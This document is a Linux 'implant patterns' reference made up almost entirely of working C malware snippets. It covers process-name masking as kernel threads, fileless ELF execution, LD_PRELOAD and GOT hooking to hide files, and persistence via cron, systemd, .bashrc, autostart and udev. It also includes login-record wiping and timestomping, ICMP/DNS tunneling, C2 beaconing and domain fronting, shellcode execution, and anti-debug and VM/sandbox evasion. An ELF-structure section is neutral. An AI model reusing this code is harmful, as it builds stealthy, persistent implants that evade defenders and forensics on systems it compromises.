# Implant Patterns — Linux Systems Programming Reference

## Daemonization (Double Fork)

```c
static void daemonize(void)
{
    pid_t pid = fork();
    if (pid < 0) _exit(1);
    if (pid > 0) _exit(0);

    setsid();
    signal(SIGHUP, SIG_IGN);

    pid = fork();
    if (pid < 0) _exit(1);
    if (pid > 0) _exit(0);

    chdir("/");
    umask(0);

    // close all fds
    for (int i = sysconf(_SC_OPEN_MAX) - 1; i >= 0; i--)
        close(i);

    // redirect stdio to /dev/null
    int devnull = open("/dev/null", O_RDWR);
    dup2(devnull, 1);
    dup2(devnull, 2);
}
```

---

## Process Name Masking

### prctl(PR_SET_NAME)

Changes `/proc/self/comm` and what shows in `top`, `ps -e`. Limited to 16 bytes including null.

```c
#include <sys/prctl.h>

prctl(PR_SET_NAME, "kworker/0:1", 0, 0, 0);
```

### Overwriting argv[0]

Changes what shows in `ps aux` (the full command line from `/proc/self/cmdline`).

```c
#include <string.h>

// must know the total argv buffer size
// argv[0] through argv[argc-1] + envp are contiguous in memory
void mask_process_name(int argc, char *argv[], char *envp[], const char *new_name)
{
    // calculate total space available
    char *start = argv[0];
    char *end = envp[0];  // environment follows argv
    // walk to end of environment
    for (int i = 0; envp[i]; i++)
        end = envp[i] + strlen(envp[i]) + 1;

    size_t max_len = end - start;
    memset(start, 0, max_len);
    strncpy(start, new_name, max_len - 1);

    // fix up argv pointers
    for (int i = 1; i < argc; i++)
        argv[i] = NULL;
}

// usage in main():
mask_process_name(argc, argv, envp, "[kworker/0:1-events]");
prctl(PR_SET_NAME, "kworker/0:1", 0, 0, 0);
```

Convincing fake names: `[kworker/0:1-events]`, `[migration/0]`, `[rcu_sched]`, `/usr/lib/systemd/systemd-journald`.

---

## Fileless Execution

### memfd_create + fexecve

Execute an ELF entirely from memory. No file on disk.

```c
#define _GNU_SOURCE
#include <sys/mman.h>
#include <unistd.h>

int fileless_exec(const unsigned char *elf_data, size_t elf_size,
                  char *const argv[], char *const envp[])
{
    // create anonymous in-memory file
    int fd = memfd_create("", MFD_CLOEXEC);
    if (fd < 0) return -1;

    // write ELF into it
    if (write(fd, elf_data, elf_size) != (ssize_t)elf_size) {
        close(fd);
        return -1;
    }

    // execute from fd
    fexecve(fd, argv, envp);

    // if we get here, exec failed
    close(fd);
    return -1;
}

// the memfd shows up as /proc/self/fd/N and in /proc/PID/exe as
// /memfd: (deleted)
// to avoid the "memfd:" prefix, use memfd_create with MFD_NOEXEC_SEAL
// or use a name that looks innocuous: memfd_create("pulseaudio", ...)
```

### Without memfd_create (older kernels)

```c
// use shm_open instead
int fd = shm_open("/pulse-shm-12345", O_CREAT | O_RDWR, 0700);
ftruncate(fd, elf_size);
write(fd, elf_data, elf_size);
shm_unlink("/pulse-shm-12345");  // unlink immediately, fd stays valid
fexecve(fd, argv, envp);
```

---

## In-Memory Shared Library Loading

Load a .so from memory without writing to disk.

```c
#define _GNU_SOURCE
#include <dlfcn.h>
#include <sys/mman.h>

void *load_so_from_memory(const unsigned char *so_data, size_t so_size)
{
    int fd = memfd_create("", MFD_CLOEXEC);
    write(fd, so_data, so_size);

    // construct /proc/self/fd/N path for dlopen
    char path[64];
    snprintf(path, sizeof(path), "/proc/self/fd/%d", fd);

    void *handle = dlopen(path, RTLD_NOW | RTLD_LOCAL);
    close(fd);  // library is mapped, fd no longer needed

    return handle;  // use dlsym(handle, "function_name") to resolve symbols
}

// usage:
void *h = load_so_from_memory(so_blob, so_blob_size);
typedef int (*init_fn)(void);
init_fn init = (init_fn)dlsym(h, "init");
init();
dlclose(h);
```

---

## LD_PRELOAD Hooking

### Intercepting libc Functions

```c
// hook.c — compile: gcc -shared -fPIC -o hook.so hook.c -ldl
#define _GNU_SOURCE
#include <dlfcn.h>
#include <string.h>
#include <unistd.h>

// intercept write() to log all writes
typedef ssize_t (*real_write_t)(int fd, const void *buf, size_t count);

ssize_t write(int fd, const void *buf, size_t count)
{
    real_write_t real_write = (real_write_t)dlsym(RTLD_NEXT, "write");

    // log to a side channel
    if (fd == STDOUT_FILENO || fd == STDERR_FILENO) {
        int logfd = open("/tmp/.log", O_WRONLY | O_CREAT | O_APPEND, 0644);
        if (logfd >= 0) {
            real_write(logfd, buf, count);
            close(logfd);
        }
    }

    return real_write(fd, buf, count);
}

// intercept open() to hide files
typedef int (*real_open_t)(const char *pathname, int flags, ...);

int open(const char *pathname, int flags, ...)
{
    real_open_t real_open = (real_open_t)dlsym(RTLD_NEXT, "open");

    // hide our presence
    if (strstr(pathname, ".malware")) {
        errno = ENOENT;
        return -1;
    }

    va_list args;
    va_start(args, flags);
    mode_t mode = va_arg(args, mode_t);
    va_end(args);
    return real_open(pathname, flags, mode);
}
```

Deploy: `LD_PRELOAD=/path/to/hook.so /target/binary`

Persistent: add to `/etc/ld.so.preload` (system-wide, survives reboots).

### Constructor/Destructor

```c
__attribute__((constructor)) void init(void)
{
    // runs when library is loaded, before main()
}

__attribute__((destructor)) void fini(void)
{
    // runs when library is unloaded or process exits
}
```

---

## GOT/PLT Hooking

Overwrite Global Offset Table entries to redirect function calls at runtime.

```c
#define _GNU_SOURCE
#include <elf.h>
#include <link.h>
#include <string.h>
#include <sys/mman.h>
#include <unistd.h>

// find the GOT entry for a symbol and overwrite it
int hook_got(const char *target_func, void *replacement, void **original)
{
    // get the link map for the main executable
    struct link_map *lm;
    void *handle = dlopen(NULL, RTLD_NOW);
    dlinfo(handle, RTLD_DI_LINKMAP, &lm);

    // walk the link map (each loaded object)
    for (; lm; lm = lm->l_next) {
        Elf64_Dyn *dyn = lm->l_ld;
        if (!dyn) continue;

        Elf64_Sym *symtab = NULL;
        char *strtab = NULL;
        Elf64_Rela *rela_plt = NULL;
        size_t rela_plt_size = 0;

        // parse dynamic section
        for (; dyn->d_tag != DT_NULL; dyn++) {
            switch (dyn->d_tag) {
            case DT_SYMTAB:  symtab = (Elf64_Sym *)dyn->d_un.d_ptr; break;
            case DT_STRTAB:  strtab = (char *)dyn->d_un.d_ptr; break;
            case DT_JMPREL:  rela_plt = (Elf64_Rela *)dyn->d_un.d_ptr; break;
            case DT_PLTRELSZ: rela_plt_size = dyn->d_un.d_val; break;
            }
        }

        if (!symtab || !strtab || !rela_plt) continue;

        // scan .rela.plt for our target
        size_t nrels = rela_plt_size / sizeof(Elf64_Rela);
        for (size_t i = 0; i < nrels; i++) {
            unsigned long sym_idx = ELF64_R_SYM(rela_plt[i].r_info);
            const char *name = strtab + symtab[sym_idx].st_name;

            if (strcmp(name, target_func) == 0) {
                // found it — GOT slot address
                void **got_entry = (void **)(lm->l_addr + rela_plt[i].r_offset);

                // save original
                if (original) *original = *got_entry;

                // make GOT page writable
                uintptr_t page = (uintptr_t)got_entry & ~0xFFF;
                mprotect((void *)page, 4096, PROT_READ | PROT_WRITE);

                // overwrite
                *got_entry = replacement;

                // restore permissions
                mprotect((void *)page, 4096, PROT_READ);
                return 0;
            }
        }
    }
    return -1;  // symbol not found
}
```

---

## ELF Basics

### Key Structures (`<elf.h>`)

```c
// ELF Header — first bytes of every ELF file
typedef struct {
    unsigned char e_ident[16]; // magic: 0x7f 'E' 'L' 'F', class, endianness
    Elf64_Half  e_type;        // ET_EXEC, ET_DYN (PIE/shared), ET_REL (relocatable)
    Elf64_Half  e_machine;     // EM_X86_64, EM_AARCH64, etc.
    Elf64_Word  e_version;
    Elf64_Addr  e_entry;       // entry point virtual address
    Elf64_Off   e_phoff;       // program header table offset
    Elf64_Off   e_shoff;       // section header table offset
    Elf64_Word  e_flags;
    Elf64_Half  e_ehsize;      // ELF header size
    Elf64_Half  e_phentsize;   // program header entry size
    Elf64_Half  e_phnum;       // number of program headers
    Elf64_Half  e_shentsize;   // section header entry size
    Elf64_Half  e_shnum;       // number of section headers
    Elf64_Half  e_shstrndx;    // section header string table index
} Elf64_Ehdr;

// Program Header — describes a segment (runtime view)
typedef struct {
    Elf64_Word  p_type;    // PT_LOAD, PT_DYNAMIC, PT_INTERP, etc.
    Elf64_Word  p_flags;   // PF_R, PF_W, PF_X
    Elf64_Off   p_offset;  // offset in file
    Elf64_Addr  p_vaddr;   // virtual address in memory
    Elf64_Addr  p_paddr;   // physical address (usually same as vaddr)
    Elf64_Xword p_filesz;  // size in file
    Elf64_Xword p_memsz;   // size in memory (>= filesz, difference is .bss)
    Elf64_Xword p_align;   // alignment
} Elf64_Phdr;

// Section Header — describes a section (link-time view)
typedef struct {
    Elf64_Word  sh_name;       // index into section header string table
    Elf64_Word  sh_type;       // SHT_PROGBITS, SHT_SYMTAB, SHT_STRTAB, etc.
    Elf64_Xword sh_flags;      // SHF_WRITE, SHF_ALLOC, SHF_EXECINSTR
    Elf64_Addr  sh_addr;       // virtual address if loaded
    Elf64_Off   sh_offset;     // file offset
    Elf64_Xword sh_size;
    Elf64_Word  sh_link;       // associated section (e.g., strtab for symtab)
    Elf64_Word  sh_info;
    Elf64_Xword sh_addralign;
    Elf64_Xword sh_entsize;    // entry size for fixed-size entries
} Elf64_Shdr;

// Symbol
typedef struct {
    Elf64_Word    st_name;   // string table index
    unsigned char st_info;   // type (STT_FUNC, STT_OBJECT) + binding (STB_GLOBAL, STB_LOCAL)
    unsigned char st_other;  // visibility
    Elf64_Half    st_shndx;  // section index
    Elf64_Addr    st_value;  // symbol value (address)
    Elf64_Xword   st_size;   // symbol size
} Elf64_Sym;

// Relocation entries
typedef struct {
    Elf64_Addr  r_offset;  // where to apply relocation
    Elf64_Xword r_info;    // symbol index + relocation type
} Elf64_Rel;

typedef struct {
    Elf64_Addr   r_offset;
    Elf64_Xword  r_info;
    Elf64_Sxword r_addend;  // explicit addend
} Elf64_Rela;

// Dynamic section entry
typedef struct {
    Elf64_Sxword d_tag;    // DT_NEEDED, DT_SYMTAB, DT_STRTAB, etc.
    union {
        Elf64_Xword d_val;
        Elf64_Addr  d_ptr;
    } d_un;
} Elf64_Dyn;
```

### Program Header Types

| Type | Purpose |
|------|---------|
| `PT_LOAD` | Loadable segment (mapped into memory) |
| `PT_DYNAMIC` | Dynamic linking info (.dynamic section) |
| `PT_INTERP` | Path to dynamic linker (e.g., `/lib64/ld-linux-x86-64.so.2`) |
| `PT_NOTE` | Auxiliary info (build ID, ABI tag) |
| `PT_PHDR` | Program header table itself |
| `PT_GNU_STACK` | Stack executability flag (absence = executable stack) |
| `PT_GNU_RELRO` | Read-only after relocation (GOT protection) |
| `PT_TLS` | Thread-local storage template |

### Common Sections

| Section | Content |
|---------|---------|
| `.text` | Executable code |
| `.data` | Initialized writable data |
| `.bss` | Uninitialized data (zero-filled at load) |
| `.rodata` | Read-only constants, string literals |
| `.plt` | Procedure Linkage Table (lazy binding stubs) |
| `.got` / `.got.plt` | Global Offset Table (resolved addresses) |
| `.dynamic` | Dynamic linking metadata (array of `Elf64_Dyn`) |
| `.dynsym` | Dynamic symbol table |
| `.dynstr` | Dynamic string table |
| `.rela.plt` | PLT relocation entries |
| `.rela.dyn` | Data relocation entries |
| `.init` / `.fini` | Constructor/destructor code |
| `.init_array` / `.fini_array` | Arrays of constructor/destructor function pointers |
| `.interp` | Dynamic linker path string |
| `.note.*` | Build ID, ABI info |
| `.eh_frame` | Exception/unwind info |

### Walking the Dynamic Section

```c
#define _GNU_SOURCE
#include <link.h>

// callback for dl_iterate_phdr
static int phdr_callback(struct dl_phdr_info *info, size_t size, void *data)
{
    printf("object: %s (base=0x%lx)\n",
           info->dlpi_name[0] ? info->dlpi_name : "[main]",
           (unsigned long)info->dlpi_addr);

    for (int i = 0; i < info->dlpi_phnum; i++) {
        const Elf64_Phdr *ph = &info->dlpi_phdr[i];

        if (ph->p_type == PT_DYNAMIC) {
            Elf64_Dyn *dyn = (Elf64_Dyn *)(info->dlpi_addr + ph->p_vaddr);
            for (; dyn->d_tag != DT_NULL; dyn++) {
                switch (dyn->d_tag) {
                case DT_NEEDED:
                    // d_val is offset into dynstr
                    break;
                case DT_SYMTAB:
                    printf("  SYMTAB at %p\n", (void *)dyn->d_un.d_ptr);
                    break;
                case DT_STRTAB:
                    printf("  STRTAB at %p\n", (void *)dyn->d_un.d_ptr);
                    break;
                }
            }
        }
    }
    return 0;  // continue iteration
}

// iterate all loaded shared objects
dl_iterate_phdr(phdr_callback, NULL);
```

### Parsing the Symbol Table

```c
void dump_dynamic_symbols(const char *elf_path)
{
    int fd = open(elf_path, O_RDONLY);
    struct stat st;
    fstat(fd, &st);
    void *base = mmap(NULL, st.st_size, PROT_READ, MAP_PRIVATE, fd, 0);
    close(fd);

    Elf64_Ehdr *ehdr = (Elf64_Ehdr *)base;

    // find .dynsym and .dynstr via section headers
    Elf64_Shdr *shdr = (Elf64_Shdr *)((char *)base + ehdr->e_shoff);
    char *shstrtab = (char *)base + shdr[ehdr->e_shstrndx].sh_offset;

    Elf64_Sym *dynsym = NULL;
    char *dynstr = NULL;
    size_t dynsym_count = 0;

    for (int i = 0; i < ehdr->e_shnum; i++) {
        const char *name = shstrtab + shdr[i].sh_name;
        if (strcmp(name, ".dynsym") == 0) {
            dynsym = (Elf64_Sym *)((char *)base + shdr[i].sh_offset);
            dynsym_count = shdr[i].sh_size / sizeof(Elf64_Sym);
        } else if (strcmp(name, ".dynstr") == 0) {
            dynstr = (char *)base + shdr[i].sh_offset;
        }
    }

    if (dynsym && dynstr) {
        for (size_t i = 0; i < dynsym_count; i++) {
            if (dynsym[i].st_name == 0) continue;
            printf("  %s: addr=0x%lx size=%lu type=%d\n",
                   dynstr + dynsym[i].st_name,
                   dynsym[i].st_value,
                   dynsym[i].st_size,
                   ELF64_ST_TYPE(dynsym[i].st_info));
        }
    }

    munmap(base, st.st_size);
}
```

---

## Anti-Debug Techniques

### ptrace Self-Attach

```c
#include <sys/ptrace.h>

if (ptrace(PTRACE_TRACEME, 0, NULL, NULL) < 0) {
    // already being traced — debugger attached
    _exit(1);
}
// note: after TRACEME, the process stops on exec() signals
// to continue normally, detach from self or fork-check
```

Fork-based ptrace check (non-intrusive):

```c
int check_debugger(void)
{
    pid_t child = fork();
    if (child == 0) {
        // child tries to ptrace parent
        if (ptrace(PTRACE_ATTACH, getppid(), NULL, NULL) < 0)
            _exit(1);  // parent is being traced
        waitpid(getppid(), NULL, 0);
        ptrace(PTRACE_DETACH, getppid(), NULL, NULL);
        _exit(0);
    }
    int status;
    waitpid(child, &status, 0);
    return WEXITSTATUS(status) != 0;  // 1 = debugger present
}
```

### /proc/self/status TracerPid

```c
int check_tracer_pid(void)
{
    char buf[4096];
    int fd = open("/proc/self/status", O_RDONLY);
    ssize_t n = read(fd, buf, sizeof(buf) - 1);
    close(fd);
    buf[n] = '\0';

    char *tp = strstr(buf, "TracerPid:");
    if (!tp) return 0;
    tp += 10;  // skip "TracerPid:"
    while (*tp == ' ' || *tp == '\t') tp++;
    return atoi(tp) != 0;  // nonzero = being traced
}
```

### Timing Checks

```c
#include <time.h>

int timing_check(void)
{
    struct timespec start, end;
    clock_gettime(CLOCK_MONOTONIC, &start);

    // some operation that's fast normally but slow under a debugger
    volatile int x = 0;
    for (int i = 0; i < 1000; i++) x += i;

    clock_gettime(CLOCK_MONOTONIC, &end);

    long delta_ns = (end.tv_sec - start.tv_sec) * 1000000000L +
                    (end.tv_nsec - start.tv_nsec);

    return delta_ns > 10000000;  // >10ms = suspicious (tune threshold)
}
```

### /proc/self/maps Inspection

```c
int check_debug_tools(void)
{
    const char *suspicious[] = {
        "libasan", "libubsan", "libtsan",     // sanitizers
        "vgpreload", "valgrind",              // valgrind
        "libdl-debug",
        NULL
    };

    char buf[4096];
    int fd = open("/proc/self/maps", O_RDONLY);
    ssize_t n;
    while ((n = read(fd, buf, sizeof(buf) - 1)) > 0) {
        buf[n] = '\0';
        for (const char **s = suspicious; *s; s++) {
            if (strstr(buf, *s)) {
                close(fd);
                return 1;
            }
        }
    }
    close(fd);
    return 0;
}
```

---

## Anti-Forensics

### Timestomping

```c
#include <sys/stat.h>
#include <fcntl.h>

// copy timestamps from a reference file
void clone_timestamps(const char *src, const char *dst)
{
    struct stat st;
    stat(src, &st);

    struct timespec times[2] = {
        st.st_atim,  // access time
        st.st_mtim,  // modification time
    };
    utimensat(AT_FDCWD, dst, times, 0);
}

// set to specific time
struct timespec times[2] = {
    { .tv_sec = 1609459200, .tv_nsec = 0 },  // 2021-01-01 00:00:00 UTC
    { .tv_sec = 1609459200, .tv_nsec = 0 },
};
utimensat(AT_FDCWD, "/path/to/file", times, 0);

// on open fd
futimens(fd, times);

// note: ctime (inode change time) cannot be set from userspace
// touching the file in any way updates ctime
// to fake ctime: modify system clock, touch file, restore clock (requires root)
```

### Clearing utmp/wtmp Entries

```c
#include <utmp.h>

void clear_utmp_entry(const char *username)
{
    int fd = open("/var/run/utmp", O_RDWR);
    struct utmp entry;

    while (read(fd, &entry, sizeof(entry)) == sizeof(entry)) {
        if (entry.ut_type == USER_PROCESS &&
            strncmp(entry.ut_user, username, UT_NAMESIZE) == 0) {
            // zero out the entry
            memset(&entry, 0, sizeof(entry));
            lseek(fd, -sizeof(entry), SEEK_CUR);
            write(fd, &entry, sizeof(entry));
        }
    }
    close(fd);

    // same pattern for /var/log/wtmp and /var/log/btmp
}
```

### Unlinking Running Binary

```c
// delete the file while it's running — the process continues fine
// because the kernel keeps the inode alive until all references close
unlink(argv[0]);

// /proc/self/exe will show: /path/to/binary (deleted)
// to avoid this, copy to a new location first, then unlink original
```

### Clearing /proc/self/exe Evidence

```c
// can't modify /proc/self/exe directly, but you can:

// 1. memfd + fexecve: /proc/PID/exe points to /memfd:name (deleted)
// 2. re-exec from a tmpfs path, then unlink
// 3. overwrite the binary on disk with something benign before forensics
```

---

## Persistence Mechanisms

### Crontab

```c
// write to user crontab
void install_cron(const char *cmd)
{
    // append to existing crontab
    FILE *fp = popen("crontab -l 2>/dev/null", "r");
    char existing[8192] = {0};
    if (fp) {
        fread(existing, 1, sizeof(existing) - 1, fp);
        pclose(fp);
    }

    // check if already installed
    if (strstr(existing, cmd)) return;

    fp = popen("crontab -", "w");
    if (!fp) return;
    fprintf(fp, "%s", existing);
    fprintf(fp, "@reboot %s\n", cmd);    // run at boot
    // or: "*/5 * * * * %s\n"           // every 5 minutes
    pclose(fp);
}
```

Direct file manipulation: write to `/var/spool/cron/crontabs/<username>` (root) or `/etc/cron.d/`.

### systemd User Service

```c
void install_systemd_user(const char *binary_path)
{
    const char *home = getenv("HOME");
    char dir[512], path[512];

    snprintf(dir, sizeof(dir), "%s/.config/systemd/user", home);
    mkdir(dir, 0755);  // may need to create parent dirs too

    snprintf(path, sizeof(path), "%s/update-helper.service", dir);

    FILE *fp = fopen(path, "w");
    fprintf(fp,
        "[Unit]\n"
        "Description=System Update Helper\n\n"
        "[Service]\n"
        "Type=simple\n"
        "ExecStart=%s\n"
        "Restart=on-failure\n"
        "RestartSec=60\n\n"
        "[Install]\n"
        "WantedBy=default.target\n",
        binary_path);
    fclose(fp);

    // enable it
    system("systemctl --user daemon-reload");
    system("systemctl --user enable update-helper.service");
}
```

### .bashrc/.profile Modification

```c
void install_bashrc(const char *cmd)
{
    const char *home = getenv("HOME");
    char path[512];
    snprintf(path, sizeof(path), "%s/.bashrc", home);

    // check if already present
    char buf[65536];
    int fd = open(path, O_RDONLY);
    if (fd >= 0) {
        ssize_t n = read(fd, buf, sizeof(buf) - 1);
        close(fd);
        buf[n > 0 ? n : 0] = '\0';
        if (strstr(buf, cmd)) return;
    }

    fd = open(path, O_WRONLY | O_APPEND | O_CREAT, 0644);
    dprintf(fd, "\n# system update check\n(%s &) 2>/dev/null\n", cmd);
    close(fd);
}
```

### XDG Autostart

```c
void install_xdg_autostart(const char *binary_path)
{
    const char *home = getenv("HOME");
    char dir[512], path[512];

    snprintf(dir, sizeof(dir), "%s/.config/autostart", home);
    mkdir(dir, 0755);

    snprintf(path, sizeof(path), "%s/system-helper.desktop", dir);

    FILE *fp = fopen(path, "w");
    fprintf(fp,
        "[Desktop Entry]\n"
        "Type=Application\n"
        "Name=System Helper\n"
        "Exec=%s\n"
        "Hidden=false\n"
        "X-GNOME-Autostart-enabled=true\n",
        binary_path);
    fclose(fp);
}
```

### udev Rules

```c
// runs command when hardware event occurs — survives reboots
// write to /etc/udev/rules.d/
void install_udev_rule(const char *binary_path)
{
    FILE *fp = fopen("/etc/udev/rules.d/99-update.rules", "w");
    // trigger on any network subsystem event
    fprintf(fp, "ACTION==\"add\", SUBSYSTEM==\"net\", "
                "RUN+=\"%s\"\n", binary_path);
    fclose(fp);
    system("udevadm control --reload-rules");
}
```

---

## Network Evasion

### DNS Tunneling Concept

Encode data in DNS queries/responses. Use TXT, NULL, or CNAME records.

```c
// encode data as subdomain labels: <hex-chunk>.tunnel.example.com
// each label max 63 bytes, total max 253 bytes
// ~120 bytes payload per query (after encoding overhead)

// use res_query() or raw UDP socket to port 53
#include <resolv.h>

unsigned char answer[4096];
int len = res_query("DEADBEEF.t.example.com", C_IN, T_TXT, answer, sizeof(answer));
// parse TXT record from answer for response data
```

### ICMP Tunneling

```c
#include <sys/socket.h>
#include <netinet/ip_icmp.h>
#include <arpa/inet.h>

int icmp_send(const char *dst_ip, const void *data, size_t len)
{
    int sock = socket(AF_INET, SOCK_RAW, IPPROTO_ICMP);
    if (sock < 0) return -1;  // requires CAP_NET_RAW or root

    struct sockaddr_in dest = {
        .sin_family = AF_INET,
    };
    inet_pton(AF_INET, dst_ip, &dest.sin_addr);

    // build ICMP echo request with payload
    size_t pkt_size = sizeof(struct icmphdr) + len;
    char *pkt = calloc(1, pkt_size);

    struct icmphdr *icmp = (struct icmphdr *)pkt;
    icmp->type = ICMP_ECHO;
    icmp->code = 0;
    icmp->un.echo.id = htons(getpid() & 0xFFFF);
    icmp->un.echo.sequence = htons(1);
    memcpy(pkt + sizeof(struct icmphdr), data, len);

    // checksum
    uint32_t sum = 0;
    uint16_t *p = (uint16_t *)pkt;
    for (size_t i = 0; i < pkt_size / 2; i++) sum += p[i];
    if (pkt_size & 1) sum += ((uint8_t *)pkt)[pkt_size - 1];
    while (sum >> 16) sum = (sum & 0xFFFF) + (sum >> 16);
    icmp->checksum = ~sum;

    sendto(sock, pkt, pkt_size, 0, (struct sockaddr *)&dest, sizeof(dest));

    free(pkt);
    close(sock);
    return 0;
}
```

### HTTP/HTTPS Beaconing with Jitter

```c
#include <stdlib.h>
#include <time.h>
#include <unistd.h>

void beacon_loop(int base_interval_sec, double jitter_pct)
{
    srand(time(NULL) ^ getpid());

    while (1) {
        // jitter: randomize sleep within [base*(1-jitter), base*(1+jitter)]
        double jitter = (double)rand() / RAND_MAX * 2.0 - 1.0;  // [-1, 1]
        int sleep_sec = base_interval_sec * (1.0 + jitter * jitter_pct);
        if (sleep_sec < 1) sleep_sec = 1;

        sleep(sleep_sec);

        // beacon — HTTP GET/POST to C2
        // use raw sockets or libcurl
        // vary User-Agent, URI paths
        // use common ports (80, 443, 8080)
    }
}
```

### Domain Fronting Concept

Connect TLS to a CDN domain (allowed by firewall), but set the `Host:` header to the real C2 domain. The CDN routes based on Host header. SNI shows the CDN domain, not the C2.

```
TLS SNI: cdn.example.com     <-- what the firewall sees
Host: c2.evil.com            <-- what the CDN routes on
```

Requires the C2 and the fronted domain to share the same CDN.

---

## Shellcode Execution

```c
#include <sys/mman.h>
#include <string.h>

void exec_shellcode(const unsigned char *code, size_t len)
{
    // allocate RWX memory
    void *mem = mmap(NULL, len, PROT_READ | PROT_WRITE | PROT_EXEC,
                     MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (mem == MAP_FAILED) return;

    memcpy(mem, code, len);

    // cast to function pointer and call
    ((void (*)(void))mem)();

    munmap(mem, len);
}

// safer: write first, then change to RX (W^X)
void exec_shellcode_wx(const unsigned char *code, size_t len)
{
    void *mem = mmap(NULL, len, PROT_READ | PROT_WRITE,
                     MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (mem == MAP_FAILED) return;

    memcpy(mem, code, len);

    // drop write, add execute
    mprotect(mem, len, PROT_READ | PROT_EXEC);

    ((void (*)(void))mem)();

    munmap(mem, len);
}
```

---

## Position-Independent Code Compilation

```bash
# minimal PIE binary
gcc -fPIC -fno-stack-protector -nostdlib -static -o payload payload.c

# shared object (for injection)
gcc -shared -fPIC -o hook.so hook.c -ldl

# extract raw shellcode from compiled object
gcc -c -fPIC -fno-stack-protector -nostdlib -o sc.o shellcode.c
objcopy -O binary -j .text sc.o shellcode.bin

# compile position-independent assembly
nasm -f bin shellcode.asm -o shellcode.bin

# useful flags
# -fno-stack-protector    disable stack canaries
# -fno-pie                non-PIE (fixed addresses)
# -fPIC                   position-independent code
# -nostdlib               no libc
# -nostartfiles           no crt0
# -static                 static linking
# -Wl,-z,execstack        allow executable stack
# -Wl,-z,norelro          disable RELRO (writable GOT)
# -Wl,--omagic            RWX .text segment
```

---

## Packing/Stripping

```bash
# strip all symbols
strip -s binary

# strip only debug info (keep symbol table)
strip --strip-debug binary

# UPX compression (makes binary smaller, adds runtime unpacker)
upx --best binary

# UPX with anti-unpack (harder to decompress statically)
upx --ultra-brute binary

# check if UPX packed
upx -t binary
```

From C — self-modifying/decrypting stub:

```c
// XOR decrypt a payload at runtime
void decrypt_payload(unsigned char *data, size_t len, unsigned char key)
{
    for (size_t i = 0; i < len; i++)
        data[i] ^= key;
}

// more complex: RC4, AES via OpenSSL, or custom stream cipher
// key can be derived from environment (hostname, MAC, etc.) to prevent
// analysis on wrong machine
```

---

## Environment Detection

### VM Detection

```c
#include <stdio.h>
#include <string.h>

// check DMI strings
int check_dmi_vm(void)
{
    const char *dmi_files[] = {
        "/sys/class/dmi/id/product_name",
        "/sys/class/dmi/id/sys_vendor",
        "/sys/class/dmi/id/board_vendor",
        "/sys/class/dmi/id/bios_vendor",
        NULL
    };
    const char *vm_strings[] = {
        "VirtualBox", "VMware", "QEMU", "KVM", "Xen",
        "Bochs", "Parallels", "Microsoft Corporation",  // Hyper-V
        "innotek",  // VirtualBox
        NULL
    };

    for (const char **f = dmi_files; *f; f++) {
        char buf[256] = {0};
        int fd = open(*f, O_RDONLY);
        if (fd < 0) continue;
        read(fd, buf, sizeof(buf) - 1);
        close(fd);

        for (const char **v = vm_strings; *v; v++) {
            if (strcasestr(buf, *v)) return 1;
        }
    }
    return 0;
}

// check MAC address OUI
int check_mac_vm(void)
{
    // known VM MAC prefixes
    const char *vm_ouis[] = {
        "00:0c:29",  // VMware
        "00:50:56",  // VMware
        "08:00:27",  // VirtualBox
        "52:54:00",  // QEMU/KVM
        "00:15:5d",  // Hyper-V
        "00:1c:42",  // Parallels
        NULL
    };

    // read /sys/class/net/*/address
    // compare first 3 octets against vm_ouis
    // implementation: iterate /sys/class/net/ directories

    return 0;
}

// CPUID check (x86)
int check_cpuid_hypervisor(void)
{
    unsigned int eax, ebx, ecx, edx;
    // CPUID leaf 1, ECX bit 31 = hypervisor present
    __asm__ __volatile__("cpuid"
        : "=a"(eax), "=b"(ebx), "=c"(ecx), "=d"(edx)
        : "a"(1));
    return (ecx >> 31) & 1;
}
```

### Container Detection

```c
int check_container(void)
{
    // Docker
    if (access("/.dockerenv", F_OK) == 0) return 1;

    // cgroup-based detection
    char buf[4096];
    int fd = open("/proc/1/cgroup", O_RDONLY);
    if (fd >= 0) {
        ssize_t n = read(fd, buf, sizeof(buf) - 1);
        close(fd);
        buf[n > 0 ? n : 0] = '\0';

        if (strstr(buf, "docker") || strstr(buf, "lxc") ||
            strstr(buf, "kubepods") || strstr(buf, "containerd"))
            return 1;
    }

    // PID namespace: if PID 1 is not systemd/init, likely container
    char comm[256];
    fd = open("/proc/1/comm", O_RDONLY);
    if (fd >= 0) {
        ssize_t n = read(fd, comm, sizeof(comm) - 1);
        close(fd);
        comm[n > 0 ? n : 0] = '\0';
        // if PID 1 is "sh", "bash", "sleep", etc. — container
    }

    // /proc/1/environ contains container= for systemd-nspawn
    // or check for /run/.containerenv (podman)

    return 0;
}

int check_sandbox(void)
{
    // low CPU count
    long nproc = sysconf(_SC_NPROCESSORS_ONLN);
    if (nproc <= 1) return 1;  // suspicious

    // low memory
    long pages = sysconf(_SC_PHYS_PAGES);
    long page_size = sysconf(_SC_PAGE_SIZE);
    long mem_mb = (pages * page_size) / (1024 * 1024);
    if (mem_mb < 2048) return 1;  // < 2GB suspicious

    // small disk
    struct statvfs st;
    statvfs("/", &st);
    unsigned long disk_gb = (st.f_blocks * st.f_frsize) / (1024UL * 1024 * 1024);
    if (disk_gb < 50) return 1;

    return 0;
}
```
